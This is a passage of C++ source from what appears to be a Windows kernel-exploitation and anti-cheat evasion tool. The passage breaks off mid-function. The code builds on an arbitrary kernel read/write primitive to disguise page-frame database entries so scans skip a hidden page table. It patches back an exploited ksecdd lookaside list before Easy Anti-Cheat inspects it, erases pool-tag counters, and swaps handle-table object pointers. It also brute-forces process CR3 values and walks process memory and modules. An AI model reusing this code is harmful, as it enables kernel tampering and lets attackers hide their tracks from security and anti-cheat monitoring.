            uint8_t e1 = (uint8_t)((raw >> 16) & 0xFF);
            uint8_t loc = e1 & 0x7;
            if (!(loc == 2 || loc == 3 || loc == 4 || loc == 6 || loc == 7))
                return false;

            // PteAddress: 8 bytes at offset 0x08 — must be non-zero (page has a valid PTE)
            uint64_t pte_va = entry_base + 0x08;
            uint64_t pte_hva = hvtop(pte_va, system_dtb);
            if (!pte_hva) return false;

            uint64_t pte_addr = *(const uint64_t*)pte_hva;
            if (!pte_addr) return false;

            return true;
        }

        // Disguise a physical page's MMPFN entry so bruteforce_cr3 skips it.
        // Only modifies the specific fields bruteforce checks:
        //   ShareCount (0x18) >= 2, RefCount (u3 bits 0:15) >= 1,
        //   PageLocation (u3 bits 16:18) == 6, Priority (u3 bits 24:26) == 5,
        //   PageIdentity (u4 bits 60:62) == 0, PrototypePte (u4 bit 63) == 0.
        // PteAddress and OriginalPte are left UNTOUCHED — overwriting them with
        // another page's values causes MiIdentifyPfn/MiGetBaseResidentPage to
        // bugcheck (0x1a) when Superfetch walks the PFN database.
        // out_backup: caller-provided 6-qword array to receive original MMPFN values.
        // MUST be called with hyperspace already active.
        bool disguise_pfn_as_pagetable(uint64_t target_phys, uint64_t(&out_backup)[6]) noexcept {
            if (!hyperspace_access_ready() || !pfn_check_.ready) return false;

            constexpr uint64_t MMPFN_SIZE = 48;
            uint64_t pfn_base = pfn_check_.pfn_base;

            // Read system_dtb MMPFN as reference to validate expected values
            uint64_t ref_entry_va = pfn_base + (system_dtb >> 12) * MMPFN_SIZE;
            uint64_t ref_u3 = 0;
            {
                uint64_t hva = hvtop(ref_entry_va + 0x20, system_dtb);
                if (!hva) return false;
                ref_u3 = *(const uint64_t*)hva;
            }
            if (!(ref_u3 & 0xFFFF)) return false;
            if (((ref_u3 >> 16) & 0x7) != 6) return false;
            if (((ref_u3 >> 24) & 0x7) != 5) return false;

            uint64_t target_entry_va = pfn_base + (target_phys >> 12) * MMPFN_SIZE;
            uint64_t hva;

            // Snapshot original MMPFN fields (0x08..0x28) for restore
            constexpr int fields[] = { 1, 2, 3, 4, 5 };
            for (int i : fields) {
                hva = hvtop(target_entry_va + i * 8, system_dtb);
                if (!hva) return false;
                out_backup[i] = *(const uint64_t*)hva;
            }

            // 0x18: ShareCount — bruteforce requires >= 2
            if (out_backup[3] < 2) {
                hva = hvtop(target_entry_va + 0x18, system_dtb);
                if (!hva) return false;
                *(uint64_t*)hva = 2;
            }

            // 0x20: u3 — surgical bit modification:
            //   Keep RefCount (bits 0:15) as-is if already >= 1
            //   Set PageLocation (bits 16:18) to 6
            //   Set Priority (bits 24:26) to 5
            {
                uint64_t u3 = out_backup[4];
                u3 = (u3 & ~(0x7ULL << 16)) | (6ULL << 16);  // PageLocation = 6
                u3 = (u3 & ~(0x7ULL << 24)) | (5ULL << 24);  // Priority = 5
                if (!(u3 & 0xFFFF)) u3 |= 1;                  // RefCount >= 1
                hva = hvtop(target_entry_va + 0x20, system_dtb);
                if (!hva) return false;
                *(uint64_t*)hva = u3;
            }

            // 0x28: u4 — surgical bit modification:
            //   Clear PageIdentity (bits 60:62) and PrototypePte (bit 63)
            {
                uint64_t u4 = out_backup[5];
                u4 &= ~(0xFULL << 60);  // clear bits 60-63
                if (u4 != out_backup[5]) {
                    hva = hvtop(target_entry_va + 0x28, system_dtb);
                    if (!hva) return false;
                    *(uint64_t*)hva = u4;
                }
            }

            // 0x08 (PteAddress) and 0x10 (OriginalPte) intentionally untouched
            return true;
        }

        // Restore original MMPFN values for a disguised page.
        // Only restores the fields that disguise_pfn_as_pagetable modifies:
        //   0x18 (ShareCount), 0x20 (u3), 0x28 (u4).
        // MUST be called with hyperspace already active.
        bool undisguise_pfn(uint64_t target_phys, const uint64_t(&backup)[6]) noexcept {
            if (!hyperspace_access_ready() || !pfn_check_.ready ||
                !target_phys) return false;

            constexpr uint64_t MMPFN_SIZE = 48;
            uint64_t target_entry_va = pfn_check_.pfn_base + (target_phys >> 12) * MMPFN_SIZE;

            constexpr int fields[] = { 3, 4, 5 }; // 0x18, 0x20, 0x28
            for (int i : fields) {
                uint64_t hva = hvtop(target_entry_va + i * 8, system_dtb);
                if (!hva) return false;
                *(uint64_t*)hva = backup[i];
            }
            return true;
        }

        bool undisguise_pfn_bitmap(
            uint64_t target_phys, const uint64_t(&backup)[6]) noexcept {
            if (!pfn_check_.ready || !target_phys || !bitmap_backend_ready())
                return false;
            const uint64_t target_entry_va = pfn_check_.pfn_base +
                (target_phys >> 12) * 48;
            constexpr int fields[] = { 3, 4, 5 };
            for (int field : fields) {
                if (!bitmap_kwrite(target_entry_va + field * 8,
                                   &backup[field], sizeof(backup[field])))
                    return false;
            }
            return true;
        }

        bool query_ksec_tag(ksec_tag_counts& out) {
            out = {};
            ULONG size = 1 << 22;
            auto* buf = (uint8_t*)malloc(size);
            if (!buf) return false;
            ULONG ret = 0;
            NTSTATUS st = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)22, buf, size, &ret);
            if (st < 0) { free(buf); return false; }

            ULONG count = *(ULONG*)buf;
#pragma pack(push, 8)
            struct POOLTAG { union { UCHAR Tag[4]; ULONG TagUlong; }; ULONG PA; ULONG PF; SIZE_T PU; ULONG NA; ULONG NF; SIZE_T NU; };
#pragma pack(pop)
            auto* tags = (POOLTAG*)(buf + 8);
            for (ULONG i = 0; i < count; i++) {
                if (tags[i].TagUlong == 0x6365734B) {
                    out.paged_allocs = tags[i].PA; out.paged_frees = tags[i].PF;
                    out.nonpaged_allocs = tags[i].NA; out.nonpaged_frees = tags[i].NF;
                    free(buf); return true;
                }
            }
            free(buf); return false;
        }

        // ExInitializeLookasideListEx defaults: Depth=4, MaximumDepth=256.
        static uint32_t sanitize_lookaside_depth(uint32_t depth_and_max) {
            const uint16_t depth = (uint16_t)depth_and_max;
            const uint16_t maximum_depth = (uint16_t)(depth_and_max >> 16);
            if (depth == 0 || depth == 0xFFFF || maximum_depth == 0 || maximum_depth == 0xFFFF)
                return 0x01000004u;
            return depth_and_max;
        }

        // True when `entry` (an SLIST node pointer) is still present in the free
        // chain starting at `head`. Walks at most 128 nodes through hyperspace;
        // false means the node is consumed or the chain is unreadable, in which
        // case the exact head must not be restored.
        bool slist_chain_contains(uint64_t head, uint64_t entry) {
            constexpr uint64_t slist_ptr_mask = ~0xFULL;
            uint64_t cur = head & slist_ptr_mask;
            if (!cur)
                return false;
            for (unsigned i = 0; i != 128; ++i) {
                if (cur == entry)
                    return true;
                uint64_t next = 0;
                if (read_process_memory(cur, &next, 8, system_dtb) != 8)
                    return false;
                next &= slist_ptr_mask;
                if (!next || next == cur)
                    return false;
                cur = next;
            }
            return false;
        }

        // Parent-only: patch the ksecdd lookaside back through hyperspace (the
        // child gadgets are gone once the silo child exits). This must happen
        // before AC runs — the child leaves Depth/MaximumDepth poisoned to
        // 0xFFFF on the success path and EAC inspects this list.
        //
        // The SLIST head is restored to its exact pre-exploit snapshot whenever
        // that is provably safe (the snapshotted node is still in the free
        // chain); otherwise the head is zeroed, since restoring a head whose
        // node was concurrently popped would alias a freed block. Counters are
        // replayed from the pre-exploit snapshot and are not verified, because
        // ksecdd updates them concurrently.
        void restore_ksec_lookaside() {
            if (!m_lookaside_addr || !system_dtb)
                return;
            if (status != hyperspace_status::ready)
                return;
            if (!lookaside_backup_valid_)
                return;

            uint8_t blob[0x24]{};
            uint32_t depth_dword = sanitize_lookaside_depth((uint32_t)lookaside_backup_[0]);
            memcpy(blob + 0x10, &depth_dword, 4);
            uint32_t total_allocs = (uint32_t)lookaside_backup_[1];
            memcpy(blob + 0x14, &total_allocs, 4);
            uint32_t alloc_misses = (uint32_t)(lookaside_backup_[1] >> 32);
            memcpy(blob + 0x18, &alloc_misses, 4);
            uint32_t total_frees = (uint32_t)lookaside_backup_[2];
            memcpy(blob + 0x1C, &total_frees, 4);
            uint32_t free_misses = (uint32_t)(lookaside_backup_[2] >> 32);
            memcpy(blob + 0x20, &free_misses, 4);

            const uint64_t head_entry = lookaside_backup_[4] & ~0xFULL;
            bool restore_head_exactly = false;
            if (lookaside_backup_head_valid_ && head_entry) {
                uint64_t current_head = 0;
                if (read_process_memory(m_lookaside_addr, &current_head, 8, system_dtb) == 8)
                    restore_head_exactly = slist_chain_contains(current_head, head_entry);
            }
            uint64_t head_qwords[2]{};
            if (restore_head_exactly) {
                head_qwords[0] = lookaside_backup_[4];
                head_qwords[1] = lookaside_backup_[5];
            }
            memcpy(blob, head_qwords, 16);

            bool depth_ok = false;
            bool head_ok = !restore_head_exactly;
            for (unsigned attempt = 0; attempt != 4 && !(depth_ok && head_ok); ++attempt) {
                write_process_memory(m_lookaside_addr, blob, sizeof(blob), system_dtb);
                write_process_memory(m_lookaside_addr + 0x50, &lookaside_backup_[3], 8, system_dtb);

                uint32_t check_depth = 0;
                depth_ok =
                    read_process_memory(m_lookaside_addr + 0x10, &check_depth, 4, system_dtb) == 4 &&
                    check_depth == depth_dword;
                if (restore_head_exactly && depth_ok) {
                    uint64_t check_head[2]{};
                    head_ok =
                        read_process_memory(m_lookaside_addr, check_head, 16, system_dtb) == 16 &&
                        !memcmp(check_head, head_qwords, 16);
                }
            }

            if (!head_ok) {
                // Could not establish the original head — leave an empty list.
                uint8_t z[16]{};
                write_process_memory(m_lookaside_addr, z, 16, system_dtb);
                restore_head_exactly = false;
            }
            printf("[WEC] ksec lookaside patched back (head=%s depth_ok=%u depth=0x%08X)\n",
                   restore_head_exactly ? "restored" : "empty", depth_ok, depth_dword);
        }
        void erase_pool_tag_trace() {
            uint8_t pe_buf[0x1000]{};
            if (read_process_memory(m_kernel_base, pe_buf, sizeof(pe_buf), system_dtb) != sizeof(pe_buf)) return;

            auto dos = (IMAGE_DOS_HEADER*)pe_buf;
            if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew > 0xE00) return;
            auto nt = (IMAGE_NT_HEADERS64*)(pe_buf + dos->e_lfanew);
            if (nt->Signature != IMAGE_NT_SIGNATURE) return;

            auto sec = IMAGE_FIRST_SECTION(nt);
            uint32_t text_rva = 0, text_size = 0;
            for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
                if (sec[i].Name[0] == '.' && sec[i].Name[1] == 't') {
                    text_rva = sec[i].VirtualAddress;
                    text_size = sec[i].Misc.VirtualSize;
                    break;
                }
            }
            if (!text_rva || text_size < 48) return;

            auto* text = (uint8_t*)malloc(text_size);
            if (!text) return;
            if (read_process_memory(m_kernel_base + text_rva, text, text_size, system_dtb) != text_size) { free(text); return; }

            static constexpr uint8_t anchor[] = { 0x65, 0x8B, 0x04, 0x25, 0xA4, 0x01, 0x00, 0x00 };
            uint64_t tables_va = 0, mask_va = 0;

            for (uint32_t off = 0; off + 44 < text_size; off++) {
                if (memcmp(text + off, anchor, 8) != 0) continue;

                bool found_imul = false;
                for (int j = 8; j < 40; j++) {
                    if (text[off + j] == 0x69 &&
                        text[off + j + 2] == 0x5F && text[off + j + 3] == 0x9E &&
                        text[off + j + 4] == 0x00 && text[off + j + 5] == 0x00) {
                        found_imul = true; break;
                    }
                }
                if (!found_imul) continue;

                for (int j = 8; j < 34; j++) {
                    uint8_t b = text[off + j];
                    if ((b == 0x48 || b == 0x4C) && text[off + j + 1] == 0x8D &&
                        (text[off + j + 2] & 0xC7) == 0x05) {
                        int32_t disp;
                        memcpy(&disp, text + off + j + 3, 4);
                        tables_va = m_kernel_base + text_rva + off + j + 7 + disp;

                        int k = j + 7;
                        if (k < 34 && (text[off + k] == 0x48 || text[off + k] == 0x4C) &&
                            text[off + k + 1] == 0x8B && (text[off + k + 2] & 0xC7) == 0x05) {
                            memcpy(&disp, text + off + k + 3, 4);
                            mask_va = m_kernel_base + text_rva + off + k + 7 + disp;
                        }
                        break;
                    }
                }
                if (tables_va && mask_va) break;
            }

            free(text);
            if (!tables_va || !mask_va) return;

            uint64_t mask = 0;
            if (read_process_memory(mask_va, &mask, 8, system_dtb) != 8 || !mask) return;

            uint64_t table0 = 0;
            if (read_process_memory(tables_va, &table0, 8, system_dtb) != 8 || !table0) return;

            constexpr uint32_t KSEC_TAG = 0x6365734B;
            uint64_t h = (uint64_t)0x9E5F * KSEC_TAG;
            uint32_t idx = (uint32_t)mask & (uint32_t)(h ^ (uint32_t)(h >> 32));

            for (uint32_t i = 0; i <= (uint32_t)mask; i++) {
                uint32_t probe = (idx + i) & (uint32_t)mask;
                uint64_t entry_va = table0 + 80ULL * probe;

                uint32_t key = 0;
                if (read_process_memory(entry_va, &key, 4, system_dtb) != 4) return;
                if (key == 0) break;

                if (key == KSEC_TAG) {
                    int64_t np_a = 0, np_f = 0, p_a = 0, p_f = 0;
                    read_process_memory(entry_va + 0x10, &np_a, 8, system_dtb);
                    read_process_memory(entry_va + 0x18, &np_f, 8, system_dtb);
                    read_process_memory(entry_va + 0x28, &p_a, 8, system_dtb);
                    read_process_memory(entry_va + 0x30, &p_f, 8, system_dtb);

                    np_a -= ksec_tag_delta_.nonpaged_allocs;
                    np_f -= ksec_tag_delta_.nonpaged_frees;
                    p_a -= ksec_tag_delta_.paged_allocs;
                    p_f -= ksec_tag_delta_.paged_frees;

                    write_process_memory(entry_va + 0x10, &np_a, 8, system_dtb);
                    write_process_memory(entry_va + 0x18, &np_f, 8, system_dtb);
                    write_process_memory(entry_va + 0x28, &p_a, 8, system_dtb);
                    write_process_memory(entry_va + 0x30, &p_f, 8, system_dtb);
                    return;
                }
            }
        }

        void destroy_hyperspace() {
            if (status == hyperspace_status::destroyed)
                return;
            if (status == hyperspace_status::not_ready)
                return;

            const uint64_t pdpt_phys = pdptes_phys;
            if (status == hyperspace_status::mapped) {
                if (has_short_lived_hyperspace() &&
                    hyperspace_pml4e_published_) {
                    while (!hyperspace_pml4e_write_(
                               hyperspace_pml4e_context_, 0))
                        YieldProcessor();
                    hyperspace_pml4e_published_ = false;
                    MemoryBarrier();
                }
                else {
                    *(uint64_t*)(hyperspace_ptr +
                        (dtb + (pml4e_entry_index * 8))) = 0;
                }
            }

            if (pdptes) memset(pdptes, 0, 0x1000);
            hyperspace_depth = 0;
            force_release_hyperspace_locks();
            if (pdptes_disguised && pdpt_phys)
                undisguise_pfn_bitmap(pdpt_phys, pdptes_original_mmpfn);
            pdptes_disguised = false;
            pdptes = nullptr;
            pdptes_phys = 0;
            hyperspace_pml4e_context_ = nullptr;
            hyperspace_pml4e_read_ = nullptr;
            hyperspace_pml4e_write_ = nullptr;
            hyperspace_pml4e_value_ = 0;
            hyperspace_pml4e_switched_ = false;
            hyperspace_pml4e_published_ = false;
            status = hyperspace_status::destroyed;
        }

        bool signal_kernel_event(HANDLE h, uint64_t kernel_object, uint64_t pid) {
            HANDLE_TABLE_ENTRY entry{};
            uint64_t entry_addr = resolve_handle_entry(h, pid, entry);
            if (!entry_addr) return false;

            auto original = entry;
            entry.ObjectPointerBits = (kernel_object >> 4) & 0xFFFFFFFFFFF;
            write_process_memory(entry_addr, &entry, sizeof(entry), system_dtb);
            SetEvent(h);
            write_process_memory(entry_addr, &original, sizeof(original), system_dtb);
            return true;
        }

        uint64_t get_kernel_object_address(HANDLE h, uint64_t pid) {
            HANDLE_TABLE_ENTRY entry{};
            uint64_t entry_addr = resolve_handle_entry(h, pid, entry);
            if (!entry_addr || !entry.ObjectPointerBits)
                return 0;
            return 0xFFFF000000000000ULL | (entry.ObjectPointerBits << 4);
        }

        uint8_t decode_type_index(uint8_t encoded, uint64_t object_addr, uint8_t ObHeaderCookie) {
            return encoded ^ (ObHeaderCookie ^ (uint8_t)(object_addr >> 8));
        }

        uint64_t index_self_ref;
        bool self_ref_found;

        void get_self_pml4() {
            const uint64_t this_pfn = dtb >> 12;
            if (!is_phys_safe(dtb)) return;
            const pml4e_64* entries = reinterpret_cast<const pml4e_64*>(hyperspace_ptr + dtb);

            for (int i = 0; i < 512; i++) {
                if (entries[i].page_frame_number == this_pfn) {
                    index_self_ref = i;
                    self_ref_found = true;
                    return;
                }
            }
        }

        bool is_valid_pml4(uint64_t phys_base) {
            if (!self_ref_found)
                return true;

            if (!is_phys_safe(phys_base)) return false;
            const uint64_t this_pfn = phys_base >> 12;
            const pml4e_64* entries = reinterpret_cast<const pml4e_64*>(hyperspace_ptr + phys_base);
            return entries[index_self_ref].page_frame_number == this_pfn;
        }

        uint64_t bruteforce_cr3_internal(uint64_t base, const std::vector<uint64_t>& existing_va) {
            if (!hyperspace_access_ready() || !pfn_check_.ready) return 0;

            // Get highest physical page number
            struct {
                ULONG Reserved; ULONG TimerResolution; ULONG PageSize;
                ULONG NumberOfPhysicalPages; ULONG LowestPhysicalPageNumber;
                ULONG HighestPhysicalPageNumber; ULONG AllocationGranularity;
                ULONG_PTR MinimumUserModeAddress; ULONG_PTR MaximumUserModeAddress;
                ULONG_PTR ActiveProcessorsAffinityMask; CCHAR NumberOfProcessors;
            } sbi{};
            NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)0, &sbi, sizeof(sbi), nullptr);
            uint64_t highest_pfn = sbi.HighestPhysicalPageNumber;
            if (!highest_pfn) return 0;

            constexpr uint64_t MMPFN_SIZE = 48;
            constexpr uint64_t REFCNT_OFFSET = 0x20;

            // Cache: one hvtop per PFN database page (~85 entries per 4KB page)
            uint64_t cached_page_va = ~0ull;
            uint64_t cached_hva_base = 0;

            for (uint64_t pfn = 0; pfn < highest_pfn; pfn++) {
                // Read 8 bytes at offset 0x20: ReferenceCount(2) + e1.PageLocation(byte 2, bits 0:2)
                uint64_t refcnt_va = pfn_check_.pfn_base + pfn * MMPFN_SIZE + REFCNT_OFFSET;
                uint64_t page_va = refcnt_va & ~0xFFFull;

                // Re-resolve only when crossing a 4KB page boundary
                if (page_va != cached_page_va) {
                    cached_page_va = page_va;
                    cached_hva_base = hvtop(page_va, system_dtb);
                }
                if (!cached_hva_base) continue;

                // Need offsets 0x18..0x30 from entry — page_offset is for 0x20,
                // so we need 8 bytes before (0x18) and 16 bytes after (0x28+8)
                uint64_t page_offset = refcnt_va - page_va;
                if (page_offset < 8 || page_offset + 16 > 0x1000) continue;

                // u2 (ShareCount) @ 0x18
                uint64_t u2_raw = *(const uint64_t*)(cached_hva_base + page_offset - 8);
                if (u2_raw < 2) continue;

                // u3 @ 0x20: RefCount(0:15) + e1(16:23) + e3(24:31)
                uint64_t raw = *(const uint64_t*)(cached_hva_base + page_offset);

                // RefCount >= 1
                if (!(raw & 0xFFFF)) continue;

                // PageLocation must be Active(6)
                uint8_t loc = (uint8_t)((raw >> 16) & 0x7);
                if (loc != 6) continue;

                // e3: Priority must be 5
                uint8_t priority = (uint8_t)((raw >> 24) & 0x7);
                if (priority != 5) continue;


                // u4 @ 0x28: PfnExists (bit 54) == 1, PageIdentity (bits 60:62) == 0, PrototypePte (bit 63) == 0
                uint64_t u4_raw = *(const uint64_t*)(cached_hva_base + page_offset + 8);
                if (((u4_raw >> 60) & 0x7) != 0) continue;        // PageIdentity
                if ((u4_raw >> 63) & 1) continue;                  // PrototypePte

                uint64_t phys = pfn << 12;
                if (!is_valid_pml4(phys))
                    continue;

                uint64_t result = hvtop_safe(base, phys);
                if (!result)
                    continue;

                bool all_good = true;
                for (const auto& va : existing_va) {
                    result = hvtop_safe(va, phys);
                    if (!result) {
                        all_good = false;
                        break;
                    }
                }
                if (!all_good)
                    continue;

                if (result != 0) {
                    memcpy(cached_dirbase, (void*)(hyperspace_ptr + phys), sizeof(cached_dirbase));
                    return phys;
                }
            }
            return 0;
        }

        uint64_t bruteforce_cr3(uint64_t pid, const std::vector<uint64_t>& existing_vas) {
            index_self_ref = 0;
            self_ref_found = false;

            auto base_address = get_process_peb(pid);
            enable_hyperspace();
            get_self_pml4();

            uint64_t cr3 = bruteforce_cr3_internal(base_address, existing_vas);
            disable_hyperspace();
            return cr3;
        }

        [[nodiscard]] uint64_t get_process_peb(uint64_t target_pid) {
            if (status != hyperspace_status::mapped && bitmap_backend_ready())
                return bitmap_process_peb(static_cast<uint32_t>(target_pid));
            auto eprocess = find_eprocess(target_pid);
            if (!eprocess) return 0;

            uint64_t target_peb = 0;
            read_process_memory(eprocess + m_eprocess_peb_off, &target_peb, sizeof(target_peb), system_dtb);
            return target_peb;
        }

        [[nodiscard]] uint64_t get_process_table_code(uint64_t target_pid) {
            if (status != hyperspace_status::mapped && bitmap_backend_ready()) {
                const uint64_t eprocess = bitmap_find_eprocess(
                    static_cast<uint32_t>(target_pid));
                uint64_t table_code = 0;
                if (!eprocess || !bitmap_kread(
                        eprocess + m_eprocess_objtable_off,
                        &table_code, sizeof(table_code)) ||
                    !bitmap_kread(table_code + 8, &table_code,
                                  sizeof(table_code)))
                    return 0;
                return table_code;
            }
            auto eprocess = find_eprocess(target_pid);
            if (!eprocess) return 0;

            uint64_t table_code = 0;
            read_process_memory(eprocess + m_eprocess_objtable_off, &table_code, sizeof(table_code), system_dtb);
            read_process_memory(table_code + 8, &table_code, sizeof(table_code), system_dtb);
            return table_code;
        }

        [[nodiscard]] uint64_t get_process_dtb(uint64_t target_pid) {
            if (status != hyperspace_status::mapped && bitmap_backend_ready())
                return bitmap_process_dtb(static_cast<uint32_t>(target_pid));
            auto eprocess = find_eprocess(target_pid);
            if (!eprocess) return 0;

            uint64_t target_cr3 = 0;
            read_process_memory(eprocess + 0x28, &target_cr3, sizeof(target_cr3), system_dtb);
            return target_cr3 & 0xFFFFFFFFFFFFF000;
        }

        [[nodiscard]] std::vector<process_entry> enum_processes() {
            std::vector<process_entry> result;
            uint64_t sys = get_system_eprocess();
            if (!sys) return result;

            uint64_t curr = sys;
            for (int guard = 0; guard < 4096; guard++) {
                process_entry entry{};
                read_process_memory(curr + m_eprocess_pid_off, &entry.pid, sizeof(entry.pid), system_dtb);
                read_process_memory(curr + m_eprocess_parent_pid_off, &entry.parent_pid, sizeof(entry.parent_pid), system_dtb);
                read_process_memory(curr + 0x28, &entry.cr3, sizeof(entry.cr3), system_dtb);
                entry.cr3 &= 0xFFFFFFFFFFFFF000;
                read_process_memory(curr + m_eprocess_create_time_off, &entry.create_time, sizeof(entry.create_time), system_dtb);
                read_process_memory(curr + m_eprocess_image_name_off, &entry.image_name, 15, system_dtb);
                entry.image_name[15] = '\0';
                result.push_back(entry);

                uint64_t flink = 0;
                read_process_memory(curr + m_eprocess_flink_off, &flink, sizeof(flink), system_dtb);
                if (!flink) break;
                curr = flink - m_eprocess_flink_off;
                if (curr == sys) break;
            }

            return result;
        }

        [[nodiscard]] std::vector<module_entry> enum_process_modules(uint64_t pid) {
            if (status != hyperspace_status::mapped && bitmap_backend_ready())
                return bitmap_enum_process_modules(static_cast<uint32_t>(pid));
            std::vector<module_entry> result;
            uint64_t cr3 = get_process_dtb(pid);
            uint64_t peb = get_process_peb(pid);
            if (!cr3 || !peb) return result;

            // Reuse a caller-owned frame scope when present.
            const bool owns_hyperspace = status != hyperspace_status::mapped;
            if (owns_hyperspace) enable_hyperspace();
            if (!hyperspace_access_ready()) {
                if (owns_hyperspace && status == hyperspace_status::mapped)
                    disable_hyperspace();
                return result;
            }

            auto hv_read64 = [&](uint64_t va) -> uint64_t {
                uint64_t phys = hvtop(va, cr3);
                return phys ? *(uint64_t*)phys : 0;
                };
            auto hv_read32 = [&](uint64_t va) -> uint32_t {
                uint64_t phys = hvtop(va, cr3);
                return phys ? *(uint32_t*)phys : 0;
                };
            auto hv_read16 = [&](uint64_t va) -> uint16_t {
                uint64_t phys = hvtop(va, cr3);
                return phys ? *(uint16_t*)phys : 0;
                };

            // PEB+0x18 -> Ldr (PEB_LDR_DATA*)
            uint64_t ldr = hv_read64(peb + 0x18);
            if (!ldr) { if (owns_hyperspace) disable_hyperspace(); return result; }

            // Ldr+0x10 -> InLoadOrderModuleList (LIST_ENTRY)
            uint64_t list_head = ldr + 0x10;
            uint64_t flink = hv_read64(list_head);
            if (!flink || flink == list_head) { if (owns_hyperspace) disable_hyperspace(); return result; }

            for (int guard = 0; guard < 4096 && flink != list_head; guard++) {
                // flink points to InLoadOrderLinks (+0x00 in LDR_DATA_TABLE_ENTRY)
                module_entry mod{};
                mod.base = hv_read64(flink + 0x30);
                mod.size = hv_read32(flink + 0x40);

                // BaseDllName UNICODE_STRING at +0x58
                uint16_t name_len = hv_read16(flink + 0x58);
                uint64_t name_buf = hv_read64(flink + 0x60);

                if (name_buf && name_len > 0) {
                    size_t chars = std::min(name_len / 2, 255);
                    // read name page by page through hvtop
                    size_t read = 0;
                    while (read < chars) {
                        uint64_t phys = hvtop(name_buf + read * 2, cr3);
                        if (!phys) break;
                        size_t page_remain = (0x1000 - ((name_buf + read * 2) & 0xFFF)) / 2;
                        size_t to_copy = std::min(chars - read, page_remain);
                        memcpy(&mod.name[read], (const void*)phys, to_copy * 2);
                        read += to_copy;
                    }
                    mod.name[read] = L'\0';
                }

                if (mod.base)
                    result.push_back(mod);

                flink = hv_read64(flink);
                if (!flink) break;
            }

            if (owns_hyperspace) disable_hyperspace();
            return result;
        }

        // Walks the entire usermode page table (PML4E 0-255) and coalesces
        // contiguous pages with matching protection into regions.
        // Note: only sees present + transition pages (not pagefile/prototype PTEs).
        [[nodiscard]] std::vector<memory_region> virtual_query(uint64_t cr3) {
            std::vector<memory_region> result;

            enable_hyperspace();

            const uint64_t cr3_mapped = cr3 + hyperspace_ptr;

            // on-the-fly coalescing state
            uint64_t cur_base = 0, cur_end = 0;
            bool cur_w = false, cur_x = false, have = false;

            auto flush = [&]() {
                if (have) {
                    result.push_back({ cur_base, cur_end - cur_base, cur_w, cur_x });
                    have = false;
                }
                };
            auto emit = [&](uint64_t va, uint64_t sz, bool w, bool x) {
                if (have && va == cur_end && w == cur_w && x == cur_x) {
                    cur_end = va + sz;
                }
                else {
                    flush();
                    cur_base = va; cur_end = va + sz; cur_w = w; cur_x = x; have = true;
                }
                };

            // usermode half: PML4E indices 0-255
            for (uint64_t i4 = 0; i4 < 256; i4++) {
                uint64_t pml4e = *(const uint64_t*)(cr3_mapped + i4 * 8);
                if (!pml4e) continue;
                bool p4 = pml4e & 1;
                if (!p4 && !(pml4e & (1ull << 11))) continue;

                uint64_t pdpt_phys = (_bextr_u64(pml4e, 12, 40) << 12);
                if (pdpt_phys >= hyperspace_phys_limit) continue;

                for (uint64_t i3 = 0; i3 < 512; i3++) {
                    uint64_t pdpte = *(const uint64_t*)(pdpt_phys + hyperspace_ptr + i3 * 8);
                    if (!pdpte) continue;
                    bool p3 = pdpte & 1;
                    if (!p3 && !(pdpte & (1ull << 11))) continue;

                    if (p3 && (pdpte & (1ull << 7))) {
                        emit(canonicalize_address((i4 << 39) | (i3 << 30)),
                            0x40000000, (pdpte >> 1) & 1, !((pdpte >> 63) & 1));
                        continue;
                    }

                    uint64_t pd_phys = (_bextr_u64(pdpte, 12, 40) << 12);
                    if (pd_phys >= hyperspace_phys_limit) continue;

                    for (uint64_t i2 = 0; i2 < 512; i2++) {
                        uint64_t pde = *(const uint64_t*)(pd_phys + hyperspace_ptr + i2 * 8);
                        if (!pde) continue;
                        bool p2 = pde & 1;
                        if (!p2 && !(pde & (1ull << 11))) continue;

                        if (p2 && (pde & (1ull << 7))) {
                            emit(canonicalize_address((i4 << 39) | (i3 << 30) | (i2 << 21)),
                                0x200000, (pde >> 1) & 1, !((pde >> 63) & 1));
                            continue;
                        }

                        uint64_t pt_phys = (_bextr_u64(pde, 12, 40) << 12);
                        if (pt_phys >= hyperspace_phys_limit) continue;

                        for (uint64_t i1 = 0; i1 < 512; i1++) {
                            uint64_t pte = *(const uint64_t*)(pt_phys + hyperspace_ptr + i1 * 8);
                            if (!pte) continue;
                            bool p1 = pte & 1;
                            if (!p1 && !(pte & (1ull << 11))) continue;

                            emit(canonicalize_address((i4 << 39) | (i3 << 30) | (i2 << 21) | (i1 << 12)),
                                0x1000, (pte >> 1) & 1, !((pte >> 63) & 1));
                        }
                    }
                }
            }

            flush();
            disable_hyperspace();
            return result;
        }

    private:
        static __forceinline void copy_from_hyperspace(
            void* destination, const void* source, size_t size) noexcept {
            switch (size) {
            case 64: memcpy(destination, source, 64); return;
            case 32: memcpy(destination, source, 32); return;
            case 24: memcpy(destination, source, 24); return;
            case 16: memcpy(destination, source, 16); return;
            case 12: memcpy(destination, source, 12); return;
            case 8:  memcpy(destination, source, 8);  return;
            case 4:  memcpy(destination, source, 4);  return;
            case 2:  memcpy(destination, source, 2);  return;
            case 1:  memcpy(destination, source, 1);  return;
            default: memcpy(destination, source, size); return;
            }
        }

        static __forceinline void copy_to_hyperspace(
            void* destination, const void* source, size_t size) noexcept {
            switch (size) {
            case 64: memcpy(destination, source, 64); return;
            case 32: memcpy(destination, source, 32); return;
            case 24: memcpy(destination, source, 24); return;
            case 16: memcpy(destination, source, 16); return;
            case 12: memcpy(destination, source, 12); return;
            case 8:  memcpy(destination, source, 8);  return;
            case 4:  memcpy(destination, source, 4);  return;
            case 2:  memcpy(destination, source, 2);  return;
            case 1:  memcpy(destination, source, 1);  return;
            default: memcpy(destination, source, size); return;
            }
        }

        __forceinline uint64_t hvtop_from_pml4e(
            uint64_t address, uint64_t base, uint64_t entry) const noexcept {
            if (!hyperspace_access_ready()) return 0;
            constexpr uint64_t physical_mask = 0x000FFFFFFFFFF000ull;
            constexpr uint64_t usable_mask = 1ull | (1ull << 11);
            if (!(entry & usable_mask)) return 0;

            uint64_t table = base + (entry & physical_mask);
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 27) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            if ((entry & 0x81) == 0x81) {
                const uint64_t physical = (entry & 0xFFFFC0000000ull) +
                    (address & 0x3FFFFFFF);
                return physical < hyperspace_phys_limit ? base + physical : 0;
            }

            table = base + (entry & physical_mask);
            entry = *reinterpret_cast<const uint64_t*>(
